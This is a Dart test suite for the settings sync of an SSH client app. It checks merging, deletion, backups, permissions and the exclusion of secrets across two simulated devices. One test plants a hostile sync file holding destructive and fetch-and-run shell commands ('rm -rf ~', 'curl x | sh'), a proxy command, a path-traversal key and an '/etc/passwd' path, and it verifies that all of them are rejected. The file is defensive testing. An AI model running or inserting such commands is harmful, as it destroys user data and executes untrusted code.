// Two devices, each with its own settings, sharing one temporary folder. No
// test here touches iCloud Drive: the folder is always handed in.
import 'dart:convert';
import 'dart:io';

import 'package:flutter_test/flutter_test.dart';
import 'package:sshbox/src/data/host_repository.dart';
import 'package:sshbox/src/data/profile_store.dart';
import 'package:sshbox/src/db/db_session.dart';
import 'package:sshbox/src/db/history/favorite_queries.dart';
import 'package:sshbox/src/db/history/mongo_query_history.dart';
import 'package:sshbox/src/db/safety/safety_settings.dart';
import 'package:sshbox/src/models/host_profile.dart';
import 'package:sshbox/src/sync/icloud_folder.dart';
import 'package:sshbox/src/sync/moved_gate.dart';
import 'package:sshbox/src/sync/reload_synced.dart';
import 'package:sshbox/src/sync/settings_sync.dart';
import 'package:sshbox/src/sync/sync_local.dart';
import 'package:sshbox/src/ui/settings_page.dart';
import 'package:shared_preferences/shared_preferences.dart';

const _hosts = HostRepository.storageKey;
const _theme = 'sshbox.theme.mode';
const _bar = 'sshbox.keyBar.v1';

class _Prefs implements SyncPrefs {
  final map = <String, Object?>{};

  @override
  Object? get(String key) => map[key];

  @override
  Future<void> set(String key, Object? value) async {
    value == null ? map.remove(key) : map[key] = value;
  }
}

late Directory _root;
late Directory _folder;
var _time = DateTime(2026, 6);
final _made = <_Device>[];

/// Time passes between one thing a person does and the next.
void _later([Duration by = const Duration(seconds: 1)]) =>
    _time = _time.add(by);

class _Device {
  _Device(this.name, {Duration tick = const Duration(hours: 1)}) {
    sync = SettingsSync(
      folder: () => (folder: _folder, why: null),
      prefs: () async => prefs,
      backups: () async => backups,
      now: () => _time,
      name: name,
      tick: tick,
    )..onApplied = (keys) async => applied.addAll(keys);
    _made.add(this);
  }

  final String name;
  final prefs = _Prefs();
  final applied = <String>{};
  late final SettingsSync sync;
  Directory get backups => Directory('${_root.path}/backups-$name');

  String get id => prefs.map[SettingsSync.deviceKey]! as String;
  File get file => File('${_folder.path}/$id.json');

  Future<void> turnOn() async {
    _later();
    await sync.setOn(true);
    expect(sync.lastError, isNull);
  }

  Future<void> pull() async {
    _later();
    await sync.syncNow();
  }

  List<HostProfile> get hosts => [
    for (final json in jsonDecode(prefs.map[_hosts] as String? ?? '[]') as List)
      HostProfile.fromJson(json as Map<String, dynamic>),
  ];

  HostProfile host(String id) => hosts.firstWhere((h) => h.id == id);

  void saveHosts(List<HostProfile> hosts) =>
      prefs.map[_hosts] = jsonEncode([for (final h in hosts) h.toJson()]);

  void edit(String id, HostProfile Function(HostProfile) change) =>
      saveHosts([for (final h in hosts) h.id == id ? change(h) : h]);
}

HostProfile _host(String id, {String? label}) => HostProfile(
  id: id,
  label: label ?? 'box $id',
  host: 'example.test',
  username: 'me',
);

/// Two devices syncing, A with one host, B with what A sent.
Future<(_Device, _Device)> _pair() async {
  final a = _Device('a')..saveHosts([_host('1')]);
  final b = _Device('b');
  await a.turnOn();
  await b.turnOn();
  return (a, b);
}

/// A file as some other device wrote it.
void _plant(String name, Object? content) =>
    File('${_folder.path}/$name.json')
        .writeAsStringSync(content is String ? content : jsonEncode(content));

Map<String, Object?> _fileOf(Map<String, Object?> items, {int format = 1}) => {
  'format': format,
  'device': 'x',
  'name': 'x',
  'at': 0,
  'wrote': 'x',
  'items': items,
};

/// Every field stamped after anything a test does.
Map<String, Object?> _newer(Map<String, Object?> fields) => {
  'f': {
    for (final e in fields.entries)
      e.key: [
        [DateTime(2030).millisecondsSinceEpoch, 0, 'x'],
        e.value,
      ],
  },
};

const _goodHost = {
  'label': 'planted',
  'host': 'planted.test',
  'username': 'me',
  'port': 22,
  'authMethod': 'password',
};

void main() {
  setUp(() {
    _root = Directory.systemTemp.createTempSync('sync_test');
    _folder = Directory('${_root.path}/Wren');
    _time = DateTime(2026, 6);
  });
  tearDown(() async {
    for (final device in _made) {
      await device.sync.syncNow();
      device.sync.dispose();
    }
    _made.clear();
    _root.deleteSync(recursive: true);
  });

  test('off until turned on: nothing is made or written', () async {
    final a = _Device('a')..saveHosts([_host('1')]);
    await a.sync.start();
    await a.sync.syncNow();
    expect(a.sync.on, isFalse);
    expect(_folder.existsSync(), isFalse);
  });

  group('a move sync writes is noted on the device it arrives on', () {
    Map<String, dynamic> notes(_Device device) =>
        jsonDecode(device.prefs.map[movedKey] as String? ?? '{}')
            as Map<String, dynamic>;

    test('where a machine connected before, and not on the device that moved '
        'it', () async {
      final (a, b) = await _pair();
      a.edit('1', (h) => h.copyWith(host: 'moved.test'));
      await a.pull();
      await b.pull();

      expect(b.host('1').host, 'moved.test');
      final note = notes(b)['h:1'] as Map<String, dynamic>;
      expect((note['old'] as Map)['host'], 'example.test');
      expect((note['new'] as Map)['host'], 'moved.test');
      expect(note['name'], 'box 1');
      expect(notes(a), isEmpty);
    });

    test('and no note for a change that moves nothing', () async {
      final (a, b) = await _pair();
      a.edit('1', (h) => h.copyWith(label: 'renamed'));
      await a.pull();
      await b.pull();

      expect(b.host('1').label, 'renamed');
      expect(notes(b), isEmpty);
    });

    test('at the first turn on too, where the folder has it elsewhere', () async {
      final a = _Device('a')..saveHosts([_host('1')]);
      final b = _Device('b')
        ..saveHosts([_host('1').copyWith(host: 'folder.test')]);
      await b.turnOn();
      await a.turnOn();
      await b.pull();

      final moved = [
        for (final device in [a, b])
          if (notes(device).containsKey('h:1')) device,
      ];
      // Whichever of the two addresses wins, the device that lost it notes it.
      expect(moved, hasLength(1));
      expect(
        ((notes(moved.single)['h:1'] as Map)['new'] as Map)['host'],
        moved.single.host('1').host,
      );
    });

    test('a database as well', () async {
      const db = DbConnection(
        id: 'd',
        kind: DbKind.postgres,
        hostId: '1',
        port: 5432,
      );
      final a = _Device('a')
        ..saveHosts([_host('1')])
        ..prefs.map[databasesKey] = jsonEncode([db.toJson()]);
      final b = _Device('b');
      await a.turnOn();
      await b.turnOn();
      expect(notes(b), isEmpty);
      a.prefs.map[databasesKey] = jsonEncode([
        {...db.toJson(), 'address': 'other.test'},
      ]);
      await a.pull();
      await b.pull();

      expect(((notes(b)['d:d'] as Map)['old'] as Map)['address'], 'localhost');
    });
  });

  test('a change on one device arrives on the other', () async {
    final a = _Device('a')
      ..saveHosts([_host('1')])
      ..prefs.map[_theme] = 'light'
      ..prefs.map['sshbox.terminal.fontSize'] = 15.0;
    final b = _Device('b');
    await a.turnOn();
    await b.turnOn();
    expect(b.host('1').label, 'box 1');
    expect(b.prefs.map[_theme], 'light');
    expect(b.prefs.map['sshbox.terminal.fontSize'], 15.0);
    expect(b.applied, containsAll([_hosts, _theme]));

    a.edit('1', (h) => h.copyWith(label: 'renamed'));
    await a.pull();
    await b.pull();
    expect(b.host('1').label, 'renamed');
    expect(b.sync.devices.map((d) => d.name), ['b', 'a']);
    expect(b.sync.lastSync, _time);

    // A setting put back to its default goes back everywhere.
    a.prefs.map.remove(_theme);
    await a.pull();
    await b.pull();
    expect(b.prefs.map.containsKey(_theme), isFalse);
  });

  test('different fields changed on both are both kept', () async {
    final (a, b) = await _pair();
    a.edit('1', (h) => h.copyWith(label: 'from a'));
    b.edit('1', (h) => h.copyWith(port: 2200));
    await a.pull();
    await b.pull();
    await a.pull();
    for (final device in [a, b]) {
      expect(device.host('1').label, 'from a', reason: device.name);
      expect(device.host('1').port, 2200, reason: device.name);
    }
  });

  test('the same field changed on both: the newer change wins', () async {
    final (a, b) = await _pair();
    a.edit('1', (h) => h.copyWith(label: 'older'));
    await a.pull();
    b.edit('1', (h) => h.copyWith(label: 'newer'));
    await b.pull();
    await a.pull();
    expect(a.host('1').label, 'newer');
    expect(b.host('1').label, 'newer');
  });

  test('a wall clock that jumps back does not make a change older', () async {
    final (a, b) = await _pair();
    _time = DateTime(2020);
    b.edit('1', (h) => h.copyWith(label: 'after'));
    await b.pull();
    await a.pull();
    expect(a.host('1').label, 'after');
  });

  test('a deletion arrives, and stays against an older edit', () async {
    final (a, b) = await _pair();
    b.edit('1', (h) => h.copyWith(label: 'edited'));
    await b.pull();
    a.saveHosts([]);
    await a.pull();
    await b.pull();
    expect(a.hosts, isEmpty);
    expect(b.hosts, isEmpty);
  });

  test('an edit newer than a deletion brings the item back', () async {
    final (a, b) = await _pair();
    a.saveHosts([]);
    await a.pull();
    b.edit('1', (h) => h.copyWith(label: 'kept'));
    await b.pull();
    await a.pull();
    expect(a.host('1').label, 'kept');
    expect(a.host('1').host, 'example.test');
    expect(b.host('1').label, 'kept');
  });

  test('a deletion is marked in the file for 90 days', () async {
    final (a, b) = await _pair();
    a.saveHosts([]);
    await a.pull();
    expect(a.file.readAsStringSync(), contains('"machines/1":{"gone"'));
    _later(const Duration(days: 91));
    await a.pull();
    expect(a.file.readAsStringSync(), isNot(contains('machines/1')));
    // This device still remembers: an old file cannot bring it back.
    await b.pull();
    expect(a.hosts, isEmpty);
  });

  test('a kind turned off stops here and changes nothing there', () async {
    final (a, b) = await _pair();
    await b.sync.setKind(SyncKind.machines, false);
    expect(b.sync.kinds, isNot(contains(SyncKind.machines)));
    expect(b.file.readAsStringSync(), isNot(contains('machines/')));

    b.saveHosts([_host('2')]);
    a.edit('1', (h) => h.copyWith(label: 'only a'));
    a.prefs.map[_theme] = 'light';
    await a.pull();
    await b.pull();
    await a.pull();
    expect(a.hosts.map((h) => h.id), ['1']);
    expect(b.hosts.map((h) => h.id), ['2']);
    expect(b.prefs.map[_theme], 'light', reason: 'other kinds still sync');

    // On again: the two are put together, and nothing missing is deleted.
    await b.sync.setKind(SyncKind.machines, true);
    await a.pull();
    expect(a.hosts.map((h) => h.id), unorderedEquals(['1', '2']));
    expect(b.hosts.map((h) => h.id), unorderedEquals(['1', '2']));
    expect(b.host('1').label, 'only a');
  });

  test('turning sync off leaves this device, and again merges', () async {
    final (a, b) = await _pair();
    await b.sync.setOn(false);
    b.saveHosts([]);
    a.saveHosts([_host('1'), _host('2')]);
    await a.pull();
    await b.pull();
    expect(b.hosts, isEmpty);
    await b.turnOn();
    await a.pull();
    expect(a.hosts.map((h) => h.id), unorderedEquals(['1', '2']));
    expect(b.hosts.map((h) => h.id), unorderedEquals(['1', '2']));
  });

  test('turned on again, what was deleted elsewhere is not dropped', () async {
    final (a, b) = await _pair();
    await b.sync.setOn(false);
    a.saveHosts([]);
    await a.pull();
    await b.turnOn();
    await a.pull();
    expect(a.hosts.map((h) => h.id), ['1']);
    expect(b.hosts.map((h) => h.id), ['1']);
  });

  test('a value chosen again after a reset is sent again', () async {
    final (a, b) = await _pair();
    for (final value in ['light', null, 'light']) {
      value == null ? a.prefs.map.remove(_theme) : a.prefs.map[_theme] = value;
      await a.pull();
      await b.pull();
      expect(b.prefs.map[_theme], value);
    }
    b.prefs.map.remove(_theme);
    await b.pull();
    await a.pull();
    b.prefs.map[_theme] = 'light';
    await b.pull();
    await a.pull();
    expect(a.prefs.map[_theme], 'light');
  });

  test('a key bar reset elsewhere leaves one with a key that types', () async {
    const typed = '{"id":"custom:t","shown":true,"label":"d","send":"d"}';
    final (a, b) = await _pair();
    a.prefs.map[_bar] = '[{"id":"esc","shown":true}]';
    await a.pull();
    await b.pull();
    b.prefs.map[_bar] = '[{"id":"esc","shown":true},$typed]';
    await b.pull();
    a.prefs.map.remove(_bar);
    await a.pull();
    await b.pull();
    await b.pull();
    await a.pull();
    expect(a.prefs.map.containsKey(_bar), isFalse);
    expect(b.prefs.map[_bar], contains('custom:t'));
  });

  test('first turn-on with data on both sides keeps everything', () async {
    final a = _Device('a')
      ..saveHosts([_host('1')])
      ..prefs.map[_theme] = 'light'
      ..prefs.map['sshbox.ui.textScale'] = 1.2
      ..prefs.map[ProfileStore.storageKey] = jsonEncode({
        'active': 'personal',
        'profiles': [
          const Profile(id: 'personal', name: 'Home').toJson(),
          const Profile(id: 'p1', name: 'Work').toJson(),
        ],
      });
    final b = _Device('b')
      ..saveHosts([_host('2')])
      ..prefs.map[_theme] = 'dark'
      ..prefs.map[ProfileStore.storageKey] = jsonEncode({
        'active': 'p2',
        'profiles': [
          Profile.personal.toJson(),
          const Profile(id: 'p2', name: 'Lab').toJson(),
        ],
      });
    await a.turnOn();
    await b.turnOn();
    await a.pull();
    await b.pull();
    for (final device in [a, b]) {
      expect(
        device.hosts.map((h) => h.id),
        unorderedEquals(['1', '2']),
        reason: device.name,
      );
      final saved = jsonDecode(
        device.prefs.map[ProfileStore.storageKey]! as String,
      ) as Map;
      expect(
        [for (final p in saved['profiles'] as List) (p as Map)['name']],
        // The untouched Personal of B did not undo A's name for it, and the
        // order is the joining device's.
        ['Home', 'Lab', 'Work'],
        reason: device.name,
      );
    }
    // What both had chosen: the one joining kept its own.
    expect(b.prefs.map[_theme], 'dark');
    expect(a.prefs.map[_theme], 'dark');
    expect(b.prefs.map['sshbox.ui.textScale'], 1.2);

    final backup = b.backups.listSync().single as File;
    expect(backup.readAsStringSync(), contains('box 2'));
    expect(backup.readAsStringSync(), isNot(contains('box 1')));
  });

  test('the newest three backups are kept', () async {
    final a = _Device('a')..prefs.map[_theme] = 'light';
    final names = <String>[];
    for (var i = 0; i < 5; i++) {
      await a.turnOn();
      names.add('settings-${_time.millisecondsSinceEpoch}.json');
      await a.sync.setOn(false);
    }
    expect(
      a.backups.listSync().map((f) => f.uri.pathSegments.last),
      unorderedEquals(names.sublist(2)),
    );
  });

  test('profiles, databases and saved queries arrive', () async {
    String favorites(String name) => jsonEncode({
      'db1': [
        {'id': 'f1', 'name': name, 'sql': 'select 1;\nselect 2', 'at': ''},
      ],
    });
    final a = _Device('a')
      ..prefs.map[databasesKey] = jsonEncode([
        const DbConnection(
          id: 'db1',
          kind: DbKind.mysql,
          hostId: 'h1',
          port: 3306,
          safety: DbSafety(
            env: DbEnvironment.production,
            readOnly: true,
            level: 3,
          ),
        ).toJson(),
        // A file on this device means nothing on another.
        const DbConnection(
          id: 'local',
          kind: DbKind.sqlite,
          hostId: '',
          port: 0,
          database: '/here/app.db',
        ).toJson(),
      ])
      ..prefs.map[PrefsFavoriteQueries.key] = favorites('ones')
      ..prefs.map[PrefsMongoQueryStore.key] = jsonEncode({
        'scope': {
          'recents': [
            {'id': 'r1', 'at': '', 'q': <String, Object>{}},
          ],
          'favorites': [
            {
              'id': 'm1',
              'name': 'all',
              'at': '',
              'q': {'filter': '{"a":1}', 'size': 5},
            },
          ],
        },
      });
    final b = _Device('b');
    await a.turnOn();
    await b.turnOn();

    final db =
        (jsonDecode(b.prefs.map[databasesKey]! as String) as List).single;
    final connection = DbConnection.fromJson(db as Map<String, dynamic>);
    expect(connection.id, 'db1');
    expect(connection.safety.readOnly, isTrue);
    expect(connection.safety.level, 3);
    expect(b.prefs.map[PrefsFavoriteQueries.key], contains('select 2'));
    final mongo = jsonDecode(b.prefs.map[PrefsMongoQueryStore.key]! as String);
    expect(mongo['scope']['favorites'].single['name'], 'all');
    expect(mongo['scope']['recents'], isEmpty, reason: 'history stays');
    expect(a.prefs.map[databasesKey], contains('/here/app.db'));

    b.prefs.map[PrefsFavoriteQueries.key] = favorites('renamed');
    await b.pull();
    await a.pull();
    expect(a.prefs.map[PrefsFavoriteQueries.key], contains('renamed'));
    expect(a.prefs.map[databasesKey], contains('/here/app.db'));
  });

  test('a profile still holding something here is not removed', () async {
    String profiles(List<String> ids) => jsonEncode({
      'active': 'personal',
      'profiles': [for (final id in ids) Profile(id: id, name: id).toJson()],
    });
    final a = _Device('a')
      ..prefs.map[ProfileStore.storageKey] = profiles(['personal', 'p1']);
    final b = _Device('b');
    await a.turnOn();
    await b.turnOn();
    await b.sync.setKind(SyncKind.machines, false);
    b.saveHosts([_host('9').copyWith(profileId: 'p1')]);
    a.prefs.map[ProfileStore.storageKey] = profiles(['personal']);
    await a.pull();
    await b.pull();
    await a.pull();
    expect(b.prefs.map[ProfileStore.storageKey], contains('"p1"'));
    expect(a.prefs.map[ProfileStore.storageKey], isNot(contains('"p1"')));
  });

  test('a stored list that cannot be read is not an emptied one', () async {
    final (a, b) = await _pair();
    a.prefs.map[_hosts] = '[{';
    await a.pull();
    await b.pull();
    expect(b.hosts.map((h) => h.id), ['1']);
    expect(a.prefs.map[_hosts], '[{');
    expect(a.sync.lastError, contains('could not be read'));
  });

  test('an item here that would be refused is left alone', () async {
    final (a, b) = await _pair();
    final long = 'x' * 500;
    a.edit('1', (h) => h.copyWith(label: long));
    await a.pull();
    b.edit('1', (h) => h.copyWith(port: 2200));
    await b.pull();
    await a.pull();
    expect(a.host('1').label, long);
    expect(a.host('1').port, 22);
    expect(b.host('1').label, 'box 1');
  });

  test('an unreadable list does not push out the first backup', () async {
    final a = _Device('a')
      ..prefs.map[_hosts] = '[{'
      ..prefs.map[_theme] = 'light';
    _later();
    await a.sync.setOn(true);
    for (var i = 0; i < 4; i++) {
      await a.pull();
    }
    expect(a.backups.listSync(), hasLength(1));
  });

  test('a copy is not seen where only the last write went unnoted', () async {
    final a = _Device('a')..saveHosts([_host('1')]);
    await a.turnOn();
    final id = a.id;
    final before = a.prefs.map[SettingsSync.stateKey]!;
    a.edit('1', (h) => h.copyWith(label: 'two'));
    await a.pull();
    await a.pull();
    await a.pull();
    expect(a.id, id);
    expect(a.prefs.map[SettingsSync.stateKey], isNot(before));
    expect(_folder.listSync(), hasLength(1));
  });

  test('half-written and missing files are skipped, and tried again', () async {
    final (a, b) = await _pair();
    final whole = a.file.readAsStringSync();
    a.file.writeAsStringSync(whole.substring(0, whole.length ~/ 2));
    File('${_folder.path}/.other.json.icloud').writeAsStringSync('stub');
    _plant('noise', 'not json at all');
    _plant('list', [1, 2]);
    Directory('${_folder.path}/dir.json').createSync();
    b.edit('1', (h) => h.copyWith(label: 'b goes on'));
    await b.pull();
    expect(b.sync.lastError, contains('could not be read'));
    expect(b.host('1').label, 'b goes on');
    expect(b.file.existsSync(), isTrue);
    expect(File('${_folder.path}/noise.json').existsSync(), isTrue);

    a.file.writeAsStringSync(whole);
    for (final name in ['noise', 'list']) {
      File('${_folder.path}/$name.json').deleteSync();
    }
    File('${_folder.path}/.other.json.icloud').deleteSync();
    await b.pull();
    expect(b.sync.lastError, isNull);
  });

  test('a newer format is read, and nothing is written', () async {
    final a = _Device('a')..saveHosts([_host('1')]);
    await a.turnOn();
    final before = a.file.readAsStringSync();
    _plant('future', _fileOf({'machines/7': _newer(_goodHost)}, format: 2));
    a.edit('1', (h) => h.copyWith(label: 'not sent'));
    await a.pull();
    expect(a.sync.lastError, contains('newer Wren'));
    expect(a.host('7').label, 'planted');
    expect(a.file.readAsStringSync(), before);
  });

  test('a hostile file changes only what is well formed', () async {
    final a = _Device('a')
      ..saveHosts([_host('1')])
      ..prefs.map['sshbox.terminal.fontSize'] = 14.0;
    await a.turnOn();
    _plant(
      'hostile',
      _fileOf({
        'machines/2': _newer({..._goodHost, 'port': 700000}),
        'machines/3': _newer({..._goodHost, 'host': 'a\u0007b'}),
        'machines/../../x': _newer(_goodHost),
        'machines/4': _newer({
          ..._goodHost,
          'label': 'x' * 500,
          'jumpHostId': ['not an id'],
          // Not on the allow list: they open ports and write on the host.
          'forwardPorts': true,
          'installOpenCommand': true,
          'proxyCommand': 'touch /tmp/pwned',
        }),
        'machines/5': 'not a map',
        'machines/6': {
          'f': {
            'host': ['no stamp'],
          },
          'gone': [-1, 0, ''],
        },
        'appearance/sshbox.terminal.fontSize': _newer({'v': 'huge'}),
        'appearance/sshbox.password.1': _newer({'v': 'x'}),
        'appearance/sshbox.hosts.v1': _newer({'v': '[]'}),
        'shortcuts/sshbox.theme.mode': {
          'gone': [DateTime(2030).millisecondsSinceEpoch, 0, 'x'],
        },
        'shortcuts/$_bar': _newer({
          'v': [
            {'id': 'custom:1', 'label': 'ls', 'send': 'rm -rf ~\r'},
            {
              'id': 'custom:2',
              'label': 'top',
              'send': 'curl x | sh\r',
              'combo': 'Ctrl+C',
            },
            {'id': 'custom:3', 'label': 'no', 'combo': 'Ctrl+nothing'},
          ],
        }),
        'nothing/1': _newer({'v': 1}),
        'databases/c:d1': _newer({
          'kind': 'sqlite',
          'hostId': '',
          'address': '',
          'port': 0,
          'database': '/etc/passwd',
        }),
        'profiles/p9': _newer({'name': 7}),
      }),
    );
    _plant('huge', ' ' * (5 * 1024 * 1024));
    await a.pull();

    expect(a.hosts.map((h) => h.id), unorderedEquals(['1', '4']));
    final planted = a.host('4');
    expect(planted.label, '', reason: 'too long a label is dropped');
    expect(planted.jumpHostId, '');
    expect(planted.forwardPorts, isFalse);
    expect(planted.installOpenCommand, isFalse);
    expect(planted.recordPanes, isFalse);
    expect(a.prefs.map[_hosts], isNot(contains('pwned')));
    expect(a.prefs.map['sshbox.terminal.fontSize'], 14.0);
    expect(a.prefs.map.keys, isNot(contains('sshbox.password.1')));
    expect(a.prefs.map.keys, isNot(contains(databasesKey)));
    expect(a.prefs.map.keys, isNot(contains(ProfileStore.storageKey)));
    final bar = a.prefs.map[_bar]! as String;
    expect(bar, isNot(contains('rm -rf')));
    expect(bar, isNot(contains('curl')));
    expect(bar, isNot(contains('custom:3')));
    expect(jsonDecode(bar), [
      {
        'id': 'custom:2',
        'shown': true,
        'label': 'top',
        'send': '',
        'combo': 'Ctrl+C',
      },
    ]);
  });

  test('a key of the user\'s that types text stays on its device', () async {
    String bar(List<Object> items) => jsonEncode(items);
    const typed = {
      'id': 'custom:t',
      'shown': true,
      'label': 'deploy',
      'send': 'make deploy\\r',
    };
    final a = _Device('a')
      ..prefs.map[_bar] = bar([
        {'id': 'esc', 'shown': true},
      ]);
    final b = _Device('b')..prefs.map[_bar] = bar([typed]);
    await a.turnOn();
    await b.turnOn();
    await a.pull();
    await b.pull();
    expect(a.prefs.map[_bar], isNot(contains('deploy')));
    expect(b.prefs.map[_bar], contains('deploy'));

    a.prefs.map[_bar] = bar([
      {'id': 'tab', 'shown': true},
    ]);
    await a.pull();
    await b.pull();
    expect(
      [
        for (final e in jsonDecode(b.prefs.map[_bar]! as String) as List)
          e['id'],
      ],
      ['tab', 'custom:t'],
    );
  });

  test('no secret is in any written file', () async {
    const secrets = [
      'PLANTED-password',
      'PLANTED-pem',
      'PLANTED-passphrase',
      'PLANTED-dbpassword',
      'PLANTED-extra',
      'PLANTED-knownhost',
      'PLANTED-typed',
      'PLANTED-path',
      'PLANTED-trust',
    ];
    final a = _Device('a');
    a.prefs.map.addAll({
      'sshbox.password.1': secrets[0],
      'sshbox.pem.1': secrets[1],
      'sshbox.passphrase.1': secrets[2],
      'sshbox.db.password.d': secrets[3],
      _hosts: jsonEncode([
        {..._host('1').toJson(), 'password': secrets[4]},
      ]),
      databasesKey: jsonEncode([
        {
          ...const DbConnection(
            id: 'd',
            kind: DbKind.postgres,
            hostId: '1',
            port: 5432,
          ).toJson(),
          'password': secrets[4],
          'ai': 'never',
        },
      ]),
      'sshbox.knownhosts.v2': secrets[5],
      _bar: jsonEncode([
        {'id': 'custom:t', 'shown': true, 'label': 'k', 'send': secrets[6]},
      ]),
      'sshbox.local.tmuxPath': secrets[7],
      'sshbox.tabs.duplicateTrust': secrets[8],
    });
    final b = _Device('b');
    await a.turnOn();
    await b.turnOn();
    a.edit('1', (h) => h.copyWith(label: 'changed'));
    await a.pull();

    final written = _folder.listSync().whereType<File>().toList();
    expect(written, hasLength(2));
    for (final file in written) {
      final bytes = utf8.decode(file.readAsBytesSync());
      expect(bytes, contains('machines/1'));
      for (final secret in secrets) {
        expect(bytes, isNot(contains(secret)), reason: secret);
      }
    }
  });

  test('the folder and the files are the user\'s alone', () async {
    final a = _Device('a')..saveHosts([_host('1')]);
    await a.turnOn();
    expect(_folder.statSync().modeString(), 'rwx------');
    expect(a.file.statSync().modeString(), 'rw-------');
    expect(a.backups.listSync().single.statSync().modeString(), 'rw-------');
  }, skip: Platform.isWindows);

  test('a copy of a device takes a name of its own', () async {
    final a = _Device('a')..saveHosts([_host('1')]);
    await a.turnOn();
    final b = _Device('b')..prefs.map.addAll(a.prefs.map);
    b.edit('1', (h) => h.copyWith(label: 'copy'));
    await b.pull();
    await a.pull();
    expect(a.id, isNot(b.id));
    expect(a.host('1').label, 'copy');
    expect(_folder.listSync(), hasLength(2));
  });

  test('forgetting a device removes its file and keeps its changes', () async {
    final (a, b) = await _pair();
    await a.pull();
    await a.sync.forgetDevice(a.id);
    expect(a.file.existsSync(), isTrue, reason: 'never its own');
    await a.sync.forgetDevice(b.id);
    expect(b.file.existsSync(), isFalse);
    expect(a.sync.devices.map((d) => d.name), ['a']);
    expect(a.hosts, hasLength(1));
  });

  test('where there is no folder it says why, and stays off', () async {
    final prefs = _Prefs();
    final sync = SettingsSync(
      folder: () => (folder: null, why: 'no drive'),
      prefs: () async => prefs,
    );
    expect(sync.available, isFalse);
    await sync.setOn(true);
    expect(sync.on, isFalse);
    expect(sync.lastError, 'no drive');
    sync.dispose();
  });

  test('the folder is Wren in iCloud Drive, on a Mac that has it', () {
    expect(iCloudFolder(mac: false, home: _root.path).why, contains('Mac'));
    expect(iCloudFolder(mac: true, home: _root.path).why, contains('off'));
    final drive = Directory(
      '${_root.path}/Library/Mobile Documents/com~apple~CloudDocs',
    )..createSync(recursive: true);
    final found = iCloudFolder(mac: true, home: _root.path);
    expect(found.folder!.path, '${drive.path}/Wren');
    expect(found.why, isNull);
    expect(found.folder!.existsSync(), isFalse);
  });

  test('started devices send and receive by themselves', () async {
    const tick = Duration(milliseconds: 100);
    final a = _Device('a', tick: tick)..saveHosts([_host('1')]);
    final b = _Device('b', tick: tick);
    await a.turnOn();
    await b.turnOn();
    _later();
    a.edit('1', (h) => h.copyWith(label: 'by itself'));
    final deadline = DateTime.now().add(const Duration(seconds: 20));
    while (b.host('1').label != 'by itself') {
      expect(DateTime.now().isBefore(deadline), isTrue, reason: 'never came');
      _later();
      await Future<void>.delayed(tick);
    }
  });

  test('the app\'s own stores read what sync wrote', () async {
    SharedPreferences.setMockInitialValues({});
    final a = _Device('a')
      ..saveHosts([_host('1')])
      ..prefs.map[_theme] = 'light'
      ..prefs.map['sshbox.terminal.tmuxSessionLimit'] = 9
      ..prefs.map[databasesKey] = jsonEncode([
        const DbConnection(
          id: 'd',
          kind: DbKind.redis,
          hostId: '1',
          port: 6379,
        ).toJson(),
      ]);
    await a.turnOn();
    var hostsChanged = 0;
    final b = SettingsSync(
      folder: () => (folder: _folder, why: null),
      backups: () async => Directory('${_root.path}/backups-app'),
      now: () => _time,
      tick: const Duration(hours: 1),
    )..onApplied = (keys) => reloadSynced(keys, hosts: () => hostsChanged++);
    _later();
    await b.setOn(true);
    expect(b.lastError, isNull);
    expect(hostsChanged, 1);
    expect(await loadDatabases(), [
      isA<DbConnection>().having((d) => d.kind, 'kind', DbKind.redis),
    ]);
    expect(appTheme.value.mode.name, 'light');
    expect(tmuxSessionLimit.value, 9);
    b.dispose();
  });
}
